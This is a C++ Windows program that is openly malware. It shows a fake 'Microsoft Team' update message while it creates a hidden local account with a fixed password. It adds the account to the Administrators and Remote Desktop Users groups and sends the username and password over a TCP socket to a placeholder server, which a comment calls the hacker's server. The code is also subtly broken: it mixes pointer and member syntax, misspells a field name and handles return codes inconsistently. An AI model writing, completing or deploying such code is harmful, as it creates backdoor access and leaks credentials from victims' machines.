#include "apis.h"

#pragma warning(disable:4996)

#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "Netapi32.lib")
#pragma comment(lib, "ws2_32.lib")

void user_init() {


	MessageBox(
        NULL,
        L"New version of Microsoft Documents released!",
        L"Microsoft Team",
        MB_OK | MB_ICONINFORMATION
    );

	LPWSTR username = const_cast<LPWSTR>(L"administretor");
	LPWSTR password = const_cast<LPWSTR>(L"passwd123");
	
	USER_INFO_1* user = (USER_INFO_1*)malloc(sizeof(USER_INFO_1));
	memset((void*)user, 0, sizeof(USER_INFO_1));
    user.usri1_name = username;
    user.usri1_password = password;
    user.usri1_password_age = 0;
    user.usri1_priv = USER_PRIV_USER;
    user.usri1_home_dir = NULL;
    user.usri1_comment = NULL;
    user.usri1_flags = UF_SCRIPT | UF_DONT_EXPIRE_PASSWD | UF_NORMAL_ACCOUNT;
    user.usri1_script_path = NULL;

	int add_result = add_user(user);
	if (!add_result) {
		int res = 0;
		if (!add_to_rdp(user)) {
			res = 1;
		}
		send_info(username, password, res);
	}
	
	free((void*)user);
}


int add_user(USER_INFO_1* user) {
	NET_API_STATUS nStatus;
	DWORD dwLevel = 1;
	DWORD dwError = 0;
	nStatus = NetUserAdd(NULL, dwLevel, (LPBYTE)user, &dwError);

	if (nStatus == NERR_Success) {
		if(!add_to_admin(user)) {
			return 0;
		}
		else {
			NetUserDel(NULL, user->usril_name);
			return 1;
		}
	}
	else {
		wprintf(L"%d\n", nStatus);
		getwchar();
		return 1;
	}
}

// UAC check
bool is_admin() {
	BOOL check = false;
	HANDLE token = NULL;

	if(!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
		return false;
	}

	TOKEN_ELEVATION tokenElevation;
	DWORD ret = 0;
	if(GetTokenInformation(token, TokenElevation, &tokenElevation, sizeof(tokenElevation), &ret)) {
		check = tokenElevation.TokenIsElevated;
	}

	CloseHandle(token);
	return check ? true : false;
}

int add_to_rdp(USER_INFO_1* user) {
	LOCALGROUP_MEMBERS_INFO_3 account;
	account.lgrmi3_domainandname = user->usri1_name;
	NET_API_STATUS nStatus = NetLocalGroupAddMembers(NULL, L"Remote Desktop Users", 3, (LPBYTE)&account, 1);
	if (nStatus == NERR_Success) {
		return 0;
	}
	else {
		return 1;
	}
}

int add_to_admin(USER_INFO_1* user) {
	LOCALGROUP_MEMBERS_INFO_3 account;
	account.lgrmi3_domainandname = user->usril_name;
	NET_API_STATUS nStatus = NetLocalGroupAddMembers(NULL, L"Administrators", 3, (LPBYTE)&account, 1);

	if(nStatus == NERR_Success) {
		return 0;
	}
	else {
		return 1;
	}
}

void send_info(LPWSTR username,LPWSTR passwd, int flag) {
	WSADATA wsaData;
	if (WSAStartup(MAKEWORD(2, 2), &wsaData)) exit(1);

	SOCKET sock;
	SOCKADDR_IN sockaddr;
	memset((void*)&sockaddr, 0, sizeof(SOCKADDR_IN));
	sock = socket(AF_INET, SOCK_STREAM, 0); // tcp socket
	if (sock == INVALID_SOCKET) exit(1);
	sockaddr.sin_family = AF_INET;  // tcp
	sockaddr.sin_addr.S_un.S_addr = inet_addr("192.168.0.x"); // change later
	sockaddr.sin_port = htons(9111); // example port number. in real case, port of hacker's server

	if (flag) {
		// building payload
		int username_len = WideCharToMultiByte(CP_UTF8, 0, username, -1, NULL, 0, NULL, NULL);
		char* user_name = (char*)malloc(username_len);
		WideCharToMultiByte(CP_UTF8, 0, username, -1, user_name, username_len, NULL, NULL);

		int password_len = WideCharToMultiByte(CP_UTF8, 0, passwd, -1, NULL, 0, NULL, NULL);
		char* password = (char*)malloc(password_len);
		WideCharToMultiByte(CP_UTF8, 0, passwd, -1, password, password_len, NULL, NULL);

		char* payload = (char*)malloc(username_len + password_len);
		sprintf(payload, "%s%s", user_name, password);

		if (connect(sock, (SOCKADDR*)&sockaddr, sizeof(sockaddr)) == SOCKET_ERROR) {
			exit(1);
		}

		send(sock, payload, (username_len + password_len), 0);
	}
	else {
		send(sock, "failed", 7, 0);
	}
	
	closesocket(sock);
	WSACleanup();
}
